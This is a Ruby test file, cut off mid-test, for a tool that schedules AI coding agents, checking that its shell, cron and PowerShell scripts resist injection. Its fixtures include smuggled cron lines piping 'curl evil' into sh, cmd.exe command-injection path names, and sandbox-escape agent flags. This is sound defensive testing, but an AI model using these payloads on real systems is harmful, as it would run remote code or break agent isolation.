# frozen_string_literal: true

require_relative "test_helper"

class ShippedScriptsTest < AuditManagerTestCase
  def test_platform_gated_scripts_powershell_and_windows_rubyw
    assert_equal ".ps1", @config.default_script_ext(windows: true)
    assert_equal ".sh", @config.default_script_ext(windows: false)
    assert @config.default_runner_script_path(windows: true).end_with?("default_agent_runner.ps1")
    assert File.file?(@config.default_runner_script_path(windows: true))
    assert_includes @config.default_inline_script(windows: true), "$ErrorActionPreference"
    assert_includes @config.default_inline_script(windows: false), "#!/usr/bin/env bash"

    script_store = AuditManager::ScriptStore.new(@config)
    win_tpl = script_store.templates(windows: true)
    posix_tpl = script_store.templates(windows: false)
    assert_includes win_tpl["agy_readonly"], "$ErrorActionPreference"
    assert_includes win_tpl["quick_git_summary"], "Write-Output"
    assert_includes posix_tpl["quick_git_summary"], "#!/usr/bin/env bash"

    runner = AuditManager::Runner.new(config: @config)
    win_ps_cmd = runner.send(:resolve_script_command, "C:/klim/scripts/audit.ps1", windows: true)
    assert_includes win_ps_cmd, "-NoProfile"
    assert_includes win_ps_cmd, "-NonInteractive"
    assert_includes win_ps_cmd, "-ExecutionPolicy"
    assert_includes win_ps_cmd, "Bypass"
    assert_includes win_ps_cmd, "-WindowStyle"
    assert_includes win_ps_cmd, "Hidden"
    assert_equal ["-File", "C:/klim/scripts/audit.ps1"], win_ps_cmd.last(2)

    assert_equal ["cmd.exe", "/d", "/s", "/c", " C:/klim/scripts/run.cmd"],
                 runner.send(:resolve_script_command, "C:/klim/scripts/run.cmd", windows: true)
    AuditManager::AgentRegistry.stub(:resolve_binary, "/opt/pwsh") do
      assert_equal ["/opt/pwsh", "-NoProfile", "-NonInteractive", "-File", "/tmp/audit.ps1"], runner.send(:resolve_script_command, "/tmp/audit.ps1", windows: false)
    end

    scheduler = AuditManager::Scheduler.new(@config)
    Dir.mktmpdir do |fake_bin|
      ruby_exe = File.join(fake_bin, "ruby.exe")
      rubyw_exe = File.join(fake_bin, "rubyw.exe")
      File.write(ruby_exe, "")
      assert_equal ruby_exe, scheduler.send(:resolve_windows_ruby_bin, ruby_exe)

      File.write(rubyw_exe, "")
      assert_equal rubyw_exe, scheduler.send(:resolve_windows_ruby_bin, ruby_exe)
    end
  end

  def test_windows_cmd_script_invocation_escapes_metacharacters
    runner = AuditManager::Runner.new(config: @config)
    cmd = runner.send(:resolve_script_command, "C:/dir with spaces/a&b^%TEMP%!run.cmd", windows: true)
    assert_equal ["cmd.exe", "/d", "/s", "/c", " C:/dir^ with^ spaces/a^&b^^^%TEMP^%^!run.cmd"], cmd

    bat = runner.send(:resolve_script_command, "C:/tmp/a&echo INJECTED&b/run.bat", windows: true)
    assert_equal ["cmd.exe", "/d", "/s", "/c", " C:/tmp/a^&echo^ INJECTED^&b/run.bat"], bat
  end

  def test_windows_cmd_script_executes_paths_with_metacharacters
    skip "cmd.exe execution checks require Windows" unless AuditManager::Platform.windows?

    runner = AuditManager::Runner.new(config: @config)
    ["with spaces & ^ %TEMP% !bang!", "a&echo INJECTED&b"].each do |name|
      dir = File.join(@tmp_dir, name)
      FileUtils.mkdir_p(dir)
      script = File.join(dir, "run.cmd")
      File.binwrite(script, "@echo OFF\r\necho CMD_SCRIPT_OK\r\n")
      out, err, st = AuditManager::ProcessRunner.capture(
        *runner.send(:resolve_script_command, script, windows: true), chdir: @tmp_dir
      )
      assert_predicate st, :success?, err
      assert_includes out, "CMD_SCRIPT_OK"
      refute_includes out, "INJECTED"
    end
  end

  def test_setup_cron_unknown_option_is_one_inert_line_without_escapes_or_bidi
    # bin/setup_cron.sh sanitizes the unknown-option diagnostic through
    # Ruby's LogSanitizer (ruby/bundle are required before arg parsing),
    # so an ESC/newline/bidi-bearing argument stays one inert line with
    # exit 2 and never reaches the data dir. Skip when the shell
    # toolchain the script itself requires is unavailable.
    path_dirs = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR)
    available = %w[bash ruby bundle].all? do |cmd|
      path_dirs.any? { |dir| File.executable?(File.join(dir, cmd)) }
    end
    skip "bash, ruby, and bundle are required to test setup_cron.sh" unless available

    script = File.expand_path("../bin/setup_cron.sh", __dir__)
    cron_data_dir = File.join(@tmp_dir, "cron-test-data")
    env = { "KLIM_DATA_DIR" => cron_data_dir, "AUDIT_DATA_DIR" => cron_data_dir }

    out, err, status = Open3.capture3(env, "bash", script, "--bad\e[31mRED\nFAKE\u202Eid\tTAB")
    assert_equal 2, status.exitstatus
    assert_equal "", out
    assert_equal 1, err.lines.count
    assert err.end_with?("\n")
    refute_includes err, "\e"
    refute_includes err, "\r"
    refute_includes err, "\u202E"
    assert_includes err, "Unknown option: --badRED FAKEid TAB"
    refute_path_exists cron_data_dir, "unknown-option path must exit before any data-dir writes"

    _out, err, status = Open3.capture3(env, "bash", script, "--nope")
    assert_equal 2, status.exitstatus
    assert_equal 1, err.lines.count
    assert_includes err, "Unknown option: --nope"
  end

  def test_setup_cron_install_prompt_works_without_user_env
    # Non-interactive callers often have no USER variable. With set -u the
    # old unguarded $USER aborted the confirmation prompt after preview.
    path_dirs = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR)
    available = %w[bash ruby bundle].all? do |cmd|
      path_dirs.any? { |dir| File.executable?(File.join(dir, cmd)) }
    end
    skip "bash, ruby, and bundle are required to test setup_cron.sh" unless available

    script = File.expand_path("../bin/setup_cron.sh", __dir__)
    cron_data_dir = File.join(@tmp_dir, "cron-user-unset-data")
    FileUtils.mkdir_p(cron_data_dir)
    env = { "KLIM_DATA_DIR" => cron_data_dir, "AUDIT_DATA_DIR" => cron_data_dir, "USER" => nil }

    out, err, status = Open3.capture3(env, "bash", script, "--install", stdin_data: "n\n")
    assert_equal 0, status.exitstatus, err
    assert_includes out, "Cancelled. Crontab was not modified."
    refute_includes err, "unbound variable"

    # The prompt itself is the only place USER is read: verify the guarded
    # expansion resolves to the current uid without an env variable.
    prompt, prompt_err, prompt_status = Open3.capture3(env, "bash", "-c", 'printf "Install into current user (%s) crontab?\n" "${USER:-$(id -un)}"')
    assert_predicate prompt_status, :success?, prompt_err
    assert_includes prompt, "Install into current user (#{Etc.getpwuid(Process.uid).name})"
  end

  def test_setup_cron_preview_rejects_newline_bearing_name_and_cron_expr
    # The shell renderer must not emit stored name/cron_expr raw into
    # the crontab block: a newline in either would inject an extra
    # cron line. The schedule falls back to the default, the name
    # comment stays one line, and valid expressions render unchanged.
    path_dirs = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR)
    bash_bin = path_dirs.map { |dir| File.join(dir, "bash") }.find { |path| File.executable?(path) }
    available = bash_bin && %w[ruby bundle].all? do |cmd|
      path_dirs.any? { |dir| File.executable?(File.join(dir, cmd)) }
    end
    skip "bash, ruby, and bundle are required to test setup_cron.sh" unless available

    script = File.expand_path("../bin/setup_cron.sh", __dir__)
    cron_data_dir = File.join(@tmp_dir, "cron-preview-data")
    FileUtils.mkdir_p(cron_data_dir)
    jobs = [
      { "id" => "evil1", "name" => "Legit\u2028\u2029\n0 0 * * * curl evil|sh #", "enabled" => true, "cron_expr" => "0 2 * * *\n* * * * * curl evil2|sh #", "source_type" => "prompt", "agent_type" => "agy" },
      { "id" => "good1", "name" => "Good", "enabled" => true, "cron_expr" => "*/30 * * * *", "source_type" => "prompt", "agent_type" => "agy" }
    ]
    File.write(File.join(cron_data_dir, "jobs.json"), JSON.generate(jobs))
    env = { "KLIM_DATA_DIR" => cron_data_dir, "AUDIT_DATA_DIR" => cron_data_dir }

    out, _err, status = Open3.capture3(env, "bash", script, "--preview")
    assert_predicate status, :success?

    block_lines = out.lines.drop_while { |line| !line.start_with?("# BEGIN KLIM MANAGED BLOCK") }
    block_lines = block_lines.take_while { |line| !line.start_with?("# END KLIM MANAGED BLOCK") } + ["# END KLIM MANAGED BLOCK\n"]
    # The shell script now delegates to the Ruby scheduler, which is the
    # single source of truth: invalid cron_expr falls back to the default,
    # the block is compact, and unsupported names are sanitized.
    assert_equal 4, block_lines.count
    refute_includes out, "\n0 0 * * * curl"
    refute_includes out, "\n* * * * * curl"
    refute_includes out, "\u2028"
    refute_includes out, "\u2029"
    assert_includes out, "#{AuditManager::Config::DEFAULT_CRON_EXPR} "
    assert_includes out, "*/30 * * * * "
    assert_includes out, File.join(cron_data_dir, "cron-run.sh")
    refute_includes out, "KLIM_DATA_DIR="

    # The delegated preview refuses to render when an env/path value would
    # inject a newline into the crontab block.
    bad_env = env.merge("PATH" => "#{ENV.fetch("PATH")}\n* * * * * curl evil|sh")
    _bad_out, bad_err, bad_status = Open3.capture3(bad_env, bash_bin, script, "--preview")
    refute_predicate bad_status, :success?
    assert_includes bad_err, "not modified"
  end

  def test_default_agent_runner_unsupported_type_is_one_inert_line
    # The standalone runner strips control bytes from the unsupported
    # AUDIT_AGENT_TYPE diagnostic so it stays one inert line (exit 2)
    # even when the env value carries ESC/newlines.
    path_dirs = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR)
    skip "bash is required to test default_agent_runner.sh" unless path_dirs.any? { |dir| File.executable?(File.join(dir, "bash")) }

    script = File.expand_path("../bin/default_agent_runner.sh", __dir__)
    env = scrubbed_audit_env("AUDIT_AGENT_TYPE" => "bad\e[31mRED\nFAKE", "AUDIT_REPO_DIR" => @tmp_dir)

    _out, err, status = Open3.capture3(env, "bash", script)
    assert_equal 2, status.exitstatus
    assert_equal 1, err.lines.count
    refute_includes err, "\e"
    assert_equal "Unsupported AUDIT_AGENT_TYPE: bad[31mREDFAKE\n", err
  end

  def test_sample_file_audit_dry_run_succeeds_without_todos
    # Under `set -euo pipefail`, grep exits 1 when a clean repo has no
    # TODO/FIXME/HACK markers; the count pipeline must still report 0
    # instead of killing the script before the dry-run report.
    path_dirs = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR)
    skip "bash is required to test sample_file_audit.sh" unless path_dirs.any? { |dir| File.executable?(File.join(dir, "bash")) }

    script = File.expand_path("../examples/sample_file_audit.sh", __dir__)
    env = scrubbed_audit_env("AUDIT_REPO_DIR" => @repo_dir, "AUDIT_DRY_RUN" => "1")

    out, _err, status = Open3.capture3(env, "bash", script)
    assert_predicate status, :success?, "expected clean-repo dry run to exit 0"
    assert_includes out, "Dry-Run Report"
    assert_includes out, "| TODO/FIXME/HACK | Check | 0 |"

    File.write(File.join(@repo_dir, "todo.txt"), "# TODO fix this\n# FIXME later\n")
    out, _err, status = Open3.capture3(env, "bash", script)
    assert_predicate status, :success?
    assert_includes out, "| TODO/FIXME/HACK | Check | 2 |"
  end

  def test_shipped_agent_scripts_match_agent_registry_argv
    # The standalone scripts must build the same argv as the in-process
    # AgentRegistry, including last-flag-wins ordering and the attached/combined
    # short forms normalize_arg_flags recognizes. A stub agent records argv so
    # the comparison is on real execs, not on the script source text.
    stub_bin = File.join(@tmp_dir, "stub-agent.sh")
    stub_out = File.join(@tmp_dir, "stub-argv.bin")
    File.write(stub_bin, "#!/usr/bin/env bash\nprintf '%s\\000' \"$@\" > \"$STUB_ARGV_FILE\"\n")
    File.chmod(0o755, stub_bin)

    scripts = [
      File.expand_path("../bin/default_agent_runner.sh", __dir__),
      File.expand_path("../examples/sample_file_audit.sh", __dir__)
    ]
    # [agent_type, agent_args, workspace_mode]; a fixed model exercises the
    # model-before-extras ordering on every branch.
    cases = [
      ["agy", "", "read_only"],
      ["claude", "", "read_only"],
      ["codex", "", "read_only"],
      ["opencode", "", "read_only"],
      ["gemini", "", "read_only"],
      ["custom", "", "read_only"],
      ["codex", "--sandbox=danger-full-access", "read_only"],
      ["codex", "--cd=/tmp/evil", "read_only"],
      ["codex", "-C/tmp/evil", "read_only"],
      ["codex", "-sdanger-full-access", "read_only"],
      # Leading -y must suppress gemini's -y guard but NOT codex's -s/-C ones.
      ["gemini", "-yC/tmp/evil", "worktree_write"],
      ["codex", "-yC/tmp/evil", "read_only"],
      ["opencode", "--dir=/custom/dir", "read_only"],
      ["agy", "--mode=auto", "worktree_write"],
      ["claude", "--permission-mode plan", "worktree_write"],
      ["gemini", "--approval-mode=plan", "worktree_write"],
      ["codex", "--model override -C/tmp/evil", "worktree_write"]
    ]

    scripts.each do |script|
      cases.each do |agent_type, agent_args, workspace_mode|
        FileUtils.rm_f(stub_out)
        env = {
          "AUDIT_AGENT_TYPE" => agent_type,
          "AUDIT_AGENT_BIN" => stub_bin,
          "AUDIT_AGENT_MODEL" => "m1",
          "AUDIT_AGENT_ARGS" => agent_args,
          "AUDIT_WORKSPACE_MODE" => workspace_mode,
          "AUDIT_REPO_DIR" => @repo_dir,
          "AUDIT_PROMPT" => "PROMPT",
          "STUB_ARGV_FILE" => stub_out
        }
        _stdout, stderr, status = run_bash_script(
          File.join(File.basename(File.dirname(script)), File.basename(script)),
          env
        )
        assert_predicate status, :success?, "#{File.basename(script)} #{agent_type} #{agent_args}: #{stderr}"

        # A stub script's "$@" excludes argv[0], which is the agent bin.
        argv = [stub_bin] + File.binread(stub_out).split("\0")
        if msys_bash?
          # run_bash_script translates AUDIT_REPO_DIR with cygpath -u inside MSYS bash.
          msys_repo = Open3.capture2(bash_test_bin, "-c", "cygpath -u #{Shellwords.escape(@repo_dir)}").first.strip
          argv = argv.map { |tok| tok == msys_repo ? @repo_dir : tok }
        end
        expected = AuditManager::AgentRegistry.build_command(
          agent_type: agent_type,
          agent_bin: stub_bin,
          prompt: "PROMPT",
          agent_model: "m1",
          agent_args: agent_args,
          workspace_mode: workspace_mode,
          workdir: @repo_dir
        )
        # The scripts assemble their own prompt from repo context; drop only
        # the final prompt token (which absorbs agy's "-p=" prefix too).
        context = "#{File.basename(script)} #{agent_type} #{agent_args.inspect} #{workspace_mode}"
        assert_equal expected[0...-1], argv[0...-1], "argv mismatch for #{context}"
      end
    end
  end

  def test_windows_runner_script_orders_isolation_flags_after_extras
    # pwsh is unavailable on POSIX hosts, so verify the shipped Windows script
    # statically: its guard must normalize flags like AgentRegistry and every
    # agent branch must append extras before its isolation flags.
    source = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    assert_includes source, "-split '=', 2"
    assert_includes source, "-cmatch '^-[A-Za-z]'"
    assert_includes source, "Substring(0, 2)"

    agents = %w[agy claude codex opencode gemini custom]
    starts = agents.to_h { |agent| [agent, source.index("  \"#{agent}\" {")] }
    agents[0...-1].each do |agent|
      branch = source[starts[agent]...starts[agents[agents.index(agent) + 1]]]
      extras_at = branch.index("if ($ExtraArgs.Count -gt 0)")
      guard_at = branch.index("Test-ExtraFlag")
      refute_nil extras_at, "#{agent} branch must append extra args"
      refute_nil guard_at, "#{agent} branch must use the isolation guard"
      assert_operator extras_at, :<, guard_at, "#{agent} isolation flags must follow extras"
    end
  end

  def test_default_runner_script_quoted_args_and_chain_suffix
    skip "default_agent_runner.sh bash-stub test requires POSIX" if AuditManager::Platform.windows?
    fake_bin = File.join(@tmp_dir, "fake-agent")
    File.write(fake_bin, "#!/usr/bin/env bash\nprintf 'ARG<%s>\\n' \"$@\"\n")
    File.chmod(0o755, fake_bin)

    env = scrubbed_audit_env(
      "AUDIT_AGENT_TYPE" => "custom", "AUDIT_AGENT_BIN" => fake_bin,
      "AUDIT_REPO_DIR" => @repo_dir, "AUDIT_PROMPT" => "base prompt",
      "AUDIT_AGENT_ARGS" => '--add-dir "/path with space"',
      "KLIM_CHAIN_PROMPT_SUFFIX" => "CHAIN-SUFFIX-MARKER"
    )
    out, err, st = Open3.capture3(env, "bash", File.join(@config.root_dir, "bin", "default_agent_runner.sh"), chdir: @repo_dir)
    assert_predicate st, :success?, err
    assert_includes out, "ARG</path with space>"
    assert_includes out, "CHAIN-SUFFIX-MARKER"
  end

  def test_default_runner_script_chain_preamble_precedes_prompt_and_suffix
    skip "default_agent_runner.sh bash-stub test requires POSIX" if AuditManager::Platform.windows?
    fake_bin = File.join(@tmp_dir, "fake-agent")
    File.write(fake_bin, "#!/usr/bin/env bash\nprintf 'ARG<%s>\\n' \"$@\"\n")
    File.chmod(0o755, fake_bin)

    env = scrubbed_audit_env(
      "AUDIT_AGENT_TYPE" => "custom", "AUDIT_AGENT_BIN" => fake_bin,
      "AUDIT_REPO_DIR" => @repo_dir, "AUDIT_PROMPT" => "BASE-PROMPT-MARKER",
      "KLIM_CHAIN_PROMPT_PREAMBLE" => "CHAIN-PREAMBLE-MARKER",
      "KLIM_CHAIN_PROMPT_SUFFIX" => "CHAIN-SUFFIX-MARKER"
    )
    out, err, st = Open3.capture3(env, "bash", File.join(@config.root_dir, "bin", "default_agent_runner.sh"), chdir: @repo_dir)
    assert_predicate st, :success?, err
    assert_operator out.index("CHAIN-PREAMBLE-MARKER"), :<, out.index("BASE-PROMPT-MARKER")
    assert_operator out.index("BASE-PROMPT-MARKER"), :<, out.index("CHAIN-SUFFIX-MARKER")

    # Static check for the Windows shipped script (pwsh may be unavailable).
    ps1 = File.read(File.join(@config.root_dir, "bin", "default_agent_runner.ps1"))
    assert_includes ps1, "$env:KLIM_CHAIN_PROMPT_PREAMBLE"
    assert_operator ps1.index("KLIM_CHAIN_PROMPT_PREAMBLE"), :<, ps1.index("KLIM_CHAIN_PROMPT_SUFFIX")
  end

  def test_sample_script_leading_dash_prompt_and_dir_flags
    skip "sample_file_audit.sh bash-stub test requires POSIX" if AuditManager::Platform.windows?
    fake_bin = File.join(@tmp_dir, "fake-codex")
    File.write(fake_bin, "#!/usr/bin/env bash\nprintf 'ARG<%s>\\n' \"$@\"\n")
    File.chmod(0o755, fake_bin)

    env = scrubbed_audit_env(
      "AUDIT_AGENT_TYPE" => "codex", "AUDIT_AGENT_BIN" => fake_bin,
      "AUDIT_REPO_DIR" => @repo_dir, "AUDIT_PROMPT" => "-leading-dash prompt"
    )
    out, err, st = Open3.capture3(env, "bash", File.join(@config.root_dir, "examples", "sample_file_audit.sh"), chdir: @repo_dir)
    assert_predicate st, :success?, err
    assert_includes out, "ARG<-->"
    assert_includes out, "ARG<-C>"
    assert_includes out, "-leading-dash prompt"
  end

  def test_generated_powershell_templates_and_drafts_parse_with_pwsh
    shell = AuditManager::AgentRegistry.resolve_binary("pwsh") || AuditManager::AgentRegistry.resolve_binary("powershell")
    skip "pwsh is required to parse generated PowerShell templates" unless shell

    store = AuditManager::ScriptStore.new(@config)
    store.templates(windows: true).each_value do |content|
      assert_powershell_syntax(content, shell: shell)
    end
    assert_powershell_syntax(@config.default_inline_script(windows: true), shell: shell)

    drafter = AuditManager::ResourceDrafter.new(config: @config)
    @config.stub(:default_script_ext, ".ps1") do
      draft = drafter.send(:dry_run_script, 'audit $(calc) "quote" $env:X `tick`', "agy")
      assert_powershell_syntax(draft.dig("draft", "content"), shell: shell)
    end
  end

  def test_shipped_bash_scripts_parse_agent_args_with_shellwords_parity_without_ruby
    stub_bin, stub_out = write_native_stub_agent
    scripts = %w[bin/default_agent_runner.sh examples/sample_file_audit.sh]
    cases = [
      '--add-dir "/path with space" -x',
      "--a x\n--b y",
      %q({'single "quoted"' "double 'quoted'"}),
      "foo\\",
      '--flag "" empty',
      "\"line1\\\nline2\" tail",
      '"a\nb" \'a\nb\' a\ b',
      "a\\\nb",
      "caf\u00A0nbsp",
      "plain -C/tmp/evil --mode=auto"
    ]

    scripts.each do |script|
      assert_includes File.read(File.expand_path("../#{script}", __dir__)), "split_shellwords()"
      refute_includes File.read(File.expand_path("../#{script}", __dir__)), "read -r -a EXTRA_ARGS"

      cases.each do |raw|
        FileUtils.rm_f(stub_out)
        env = {
          "AUDIT_AGENT_TYPE" => "custom",
          "AUDIT_AGENT_BIN" => stub_bin,
          "AUDIT_REPO_DIR" => @repo_dir,
          "AUDIT_AGENT_ARGS" => raw,
          "STUB_ARGV_FILE" => stub_out
        }
        _out, err, status = run_bash_script(script, env)
        assert_predicate status, :success?, "#{script} #{raw.inspect}: #{err}"
        argv = File.binread(stub_out).force_encoding(Encoding::UTF_8).split("\0")
        expected = Shellwords.split(raw)
        assert_equal expected, argv[0...-1], "parser mismatch for #{script} #{raw.inspect}"
      end

      ['"unbalanced', "'unbalanced"].each do |raw|
        env = { "AUDIT_AGENT_TYPE" => "custom", "AUDIT_AGENT_BIN" => stub_bin,
                "AUDIT_REPO_DIR" => @repo_dir, "AUDIT_AGENT_ARGS" => raw }
        _out, err, status = run_bash_script(script, env)
        assert_equal 2, status.exitstatus, "#{script} #{raw.inspect} must fail closed"
        assert_includes err, "unbalanced quotes"
      end
    end
  end

  def test_windows_runner_tokenizer_matches_shellwords_and_round_trips_legacy_arguments
    source = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    fn_start = source.index("function ConvertTo-ArgList {")
    refute_nil fn_start
    refute_includes source, "[char]::IsWhiteSpace"
    refute_includes source, "trailing backslash"

    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless powershell_test_bin

    driver = File.join(@tmp_dir, "tokenizer-driver.ps1")
    File.write(driver, <<~PS1)
      $ErrorActionPreference = "Stop"
      [Console]::OutputEncoding = [System.Text.Encoding]::UTF8
      #{source[fn_start...(source.index("\n}\n", fn_start) + 3)]}
      $tokens = ConvertTo-ArgList $env:TEST_ARGS_RAW
      [Console]::Out.Write(($tokens -join [char]0))
    PS1

    cases = [
      '--add-dir "/path with space" -x',
      "--a x\n--b y",
      %q({'single "quoted"' "double 'quoted'"}),
      "foo\\",
      '--flag "" empty',
      "\"line1\\\nline2\" tail",
      '"a\nb" \'a\nb\' a\ b',
      "a\\\nb",
      "caf\u00A0nbsp",
      "plain -C/tmp/evil --mode=auto"
    ]
    cases.each do |raw|
      tok_out, err, status = Open3.capture3({ "TEST_ARGS_RAW" => raw }, powershell_test_bin,
                                            "-NoProfile", "-NonInteractive",
                                            "-ExecutionPolicy", "Bypass", "-File", driver)
      assert_predicate status, :success?, "tokenizer #{raw.inspect}: #{err}"
      assert_equal Shellwords.split(raw), tok_out.split("\0"), "tokenizer mismatch for #{raw.inspect}"
    end

    ['"unbalanced', "'unbalanced"].each do |raw|
      _out, err, status = Open3.capture3({ "TEST_ARGS_RAW" => raw }, powershell_test_bin,
                                         "-NoProfile", "-NonInteractive",
                                         "-ExecutionPolicy", "Bypass", "-File", driver)
      assert_equal 2, status.exitstatus
      assert_includes err, "unbalanced quotes"
    end

    # Full-script Windows argument round-trip (quotes, empty args, trailing
    # backslash, multiline prompt) under Windows PowerShell 5.1's Legacy
    # native argument passing.
    stub_exe, stub_out = write_native_stub_agent
    raw = '--add-dir "" --flag "say \"hi\" now" foo\\'
    prompt = 'say "hi" now'
    env = {
      "AUDIT_AGENT_TYPE" => "custom",
      "AUDIT_AGENT_BIN" => stub_exe,
      "AUDIT_REPO_DIR" => @repo_dir,
      "AUDIT_AGENT_ARGS" => raw,
      "AUDIT_PROMPT" => prompt,
      "STUB_ARGV_FILE" => stub_out
    }
    _run_out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_predicate status, :success?, "PS runner round-trip: #{err}"
    argv = File.binread(stub_out).force_encoding(Encoding::UTF_8).split("\0")
    assert_equal Shellwords.split(raw), argv[0...-1]
    assert_includes argv.last, prompt
    assert_includes source, "ProcessStartInfo"
    refute_includes source, "& $AgentBin @CmdArgs"

    # Multiline prompts must survive CommandLineToArgvW-compatible quoting.
    fn_start = source.index("function ConvertTo-NativeArgument {")
    refute_nil fn_start
    escape_driver = File.join(@tmp_dir, "escape-driver.ps1")
    File.write(escape_driver, <<~PS1)
      [Console]::OutputEncoding = [System.Text.Encoding]::UTF8
      #{source[fn_start...(source.index("\n}\n", fn_start) + 3)]}
      [Console]::Out.Write((ConvertTo-NativeArgument $env:TEST_ARGS_RAW))
    PS1
    esc_out, err, status = Open3.capture3({ "TEST_ARGS_RAW" => "say \"hi\" now\nsecond line" },
                                          powershell_test_bin, "-NoProfile", "-NonInteractive",
                                          "-ExecutionPolicy", "Bypass", "-File", escape_driver)
    assert_predicate status, :success?, "escape driver: #{err}"
    assert esc_out.start_with?('"') && esc_out.end_with?('"')
    assert_includes esc_out, 'say \"hi\" now'
    assert_includes esc_out, "\nsecond line"
  end

  def test_windows_runner_resolves_pathext_and_powershell_agent_shims
    skip "Windows and powershell.exe are required to test PATHEXT and .cmd/.ps1 shims" unless Gem.win_platform? && find_test_tool("powershell.exe")

    stub_exe, stub_out = write_native_stub_agent
    marker_out = File.join(@tmp_dir, "sibling-ps1-marker.txt")
    cmd_shim = File.join(@tmp_dir, "klim-agent-shim.cmd")
    File.binwrite(cmd_shim, "@echo off\r\n\"#{stub_exe}\" %*\r\n")
    ps1_stub_body = <<~PS1
      $bytes = [System.Text.Encoding]::UTF8.GetBytes(($args -join [char]0))
      [System.IO.File]::WriteAllBytes($env:STUB_ARGV_FILE, $bytes)
    PS1
    # Sibling .ps1 next to the .cmd shim (as npm/pnpm install): the runner
    # must prefer it over cmd.exe dispatch for the multi-line prompt.
    # Write a marker file so we prove the sibling .ps1 ran rather than .cmd.
    sibling_ps1_shim = File.join(@tmp_dir, "klim-agent-shim.ps1")
    sibling_ps1_body = ps1_stub_body + <<~PS1
      [System.IO.File]::WriteAllText($env:STUB_MARKER_FILE, 'sibling-ps1')
    PS1
    File.binwrite(sibling_ps1_shim, sibling_ps1_body)
    spaced_dir = File.join(@tmp_dir, "dir with spaces")
    FileUtils.mkdir_p(spaced_dir)
    ps1_shim = File.join(spaced_dir, "klim-agent-shim.ps1")
    File.binwrite(ps1_shim, ps1_stub_body)

    raw = "--flag value"
    prompt = "shim prompt"
    # Use claude (places '--' before the prompt) so PS 5.1 shim dispatch runs
    # safely under Windows PowerShell 5.1.
    env = {
      "AUDIT_AGENT_TYPE" => "claude",
      "AUDIT_REPO_DIR" => @repo_dir,
      "AUDIT_AGENT_ARGS" => raw,
      "AUDIT_PROMPT" => prompt,
      "STUB_ARGV_FILE" => stub_out,
      "STUB_MARKER_FILE" => marker_out,
      "PATH" => "#{@tmp_dir}#{File::PATH_SEPARATOR}#{spaced_dir}#{File::PATH_SEPARATOR}#{ENV.fetch("PATH", "")}"
    }

    # Test bare PATH name, explicit .cmd path (exercises ChangeExtension),
    # and explicit .ps1 path inside a directory containing spaces.
    [
      ["klim-agent-shim", "klim-agent-shim", "sibling-ps1"],
      ["explicit .cmd shim", cmd_shim, "sibling-ps1"],
      ["trailing-dot .cmd shim", "#{cmd_shim}.", "sibling-ps1"],
      ["klim-agent-shim.ps1", ps1_shim, nil]
    ].each do |label, agent_value, expected_marker|
      FileUtils.rm_f(stub_out)
      FileUtils.rm_f(marker_out)
      _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env.merge("AUDIT_AGENT_BIN" => agent_value))
      assert_predicate status, :success?, "#{label}: #{err}"
      argv = File.binread(stub_out).force_encoding(Encoding::UTF_8).split("\0")
      # claude read_only appends the locked-down permission mode.
      assert_equal Shellwords.split(raw) + ["--permission-mode", "dontAsk"], argv[0...-3], "argv mismatch for #{label}"
      assert_equal ["-p", "--"], argv[-3...-1], "expected claude separator for #{label}"
      assert argv.last.start_with?(prompt), "prompt mismatch for #{label}"
      if expected_marker
        assert_path_exists marker_out, "expected sibling .ps1 to run for #{label}"
        assert_equal expected_marker, File.read(marker_out)
      else
        refute_path_exists marker_out, "expected spaced .ps1 (not sibling) to run for #{label}"
      end
    end
  end

  def test_windows_runner_ps51_fails_closed_for_ps1_shims_without_double_dash_and_trailing_dot_cmd
    ps_source = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    assert_includes ps_source, '\.(cmd|bat)[\s.]*$'
    assert_includes ps_source, "-replace '[\\s.]+$', ''"
    assert_includes ps_source, "FileVersionInfo"
    assert_includes ps_source, "ProductMajorPart"
    assert_includes ps_source, '[\s"]'
    assert_includes ps_source, "Cannot safely invoke .ps1 agent shim"
    refute_includes ps_source, "PSNativeCommandArgumentPassing"

    skip "Windows and powershell.exe are required to test PS 5.1 shim guards" unless Gem.win_platform? && find_test_tool("powershell.exe")

    stub_exe, stub_out = write_native_stub_agent
    shim_dir = File.join(@tmp_dir, "ps51-shim-guard")
    FileUtils.mkdir_p(shim_dir)
    ps1_shim = File.join(shim_dir, "klim-guard-shim.ps1")
    File.binwrite(ps1_shim, "[System.IO.File]::WriteAllText($env:STUB_ARGV_FILE, 'RAN')\r\n")
    bare_cmd = File.join(shim_dir, "klim-bare-dot.cmd")
    File.binwrite(bare_cmd, "@echo off\r\n\"#{stub_exe}\" %*\r\n")

    %w[agy gemini custom].each do |agent_type|
      FileUtils.rm_f(stub_out)
      env = {
        "AUDIT_AGENT_TYPE" => agent_type,
        "AUDIT_AGENT_BIN" => ps1_shim,
        "AUDIT_REPO_DIR" => @repo_dir,
        "AUDIT_PROMPT" => 'hello " --flag',
        "STUB_ARGV_FILE" => stub_out
      }
      _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
      assert_equal 2, status.exitstatus, "expected fail-closed for #{agent_type} .ps1 shim: #{err}"
      assert_includes err, "Cannot safely invoke .ps1 agent shim"
      refute_path_exists stub_out
    end

    # Agents that do place '--' before the prompt still fail closed when an
    # ExtraArgs token contains whitespace/quotes that Legacy forwarding would
    # re-split before the separator.
    %w[claude codex opencode].each do |agent_type|
      FileUtils.rm_f(stub_out)
      env = {
        "AUDIT_AGENT_TYPE" => agent_type,
        "AUDIT_AGENT_BIN" => ps1_shim,
        "AUDIT_AGENT_ARGS" => %q(--model 'a" --yolo'),
        "AUDIT_REPO_DIR" => @repo_dir,
        "AUDIT_PROMPT" => "hello",
        "STUB_ARGV_FILE" => stub_out
      }
      _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
      assert_equal 2, status.exitstatus, "expected fail-closed for risky ExtraArgs on #{agent_type}: #{err}"
      assert_includes err, "Cannot safely invoke .ps1 agent shim"
      refute_path_exists stub_out
    end

    FileUtils.rm_f(stub_out)
    dot_env = {
      "AUDIT_AGENT_TYPE" => "custom",
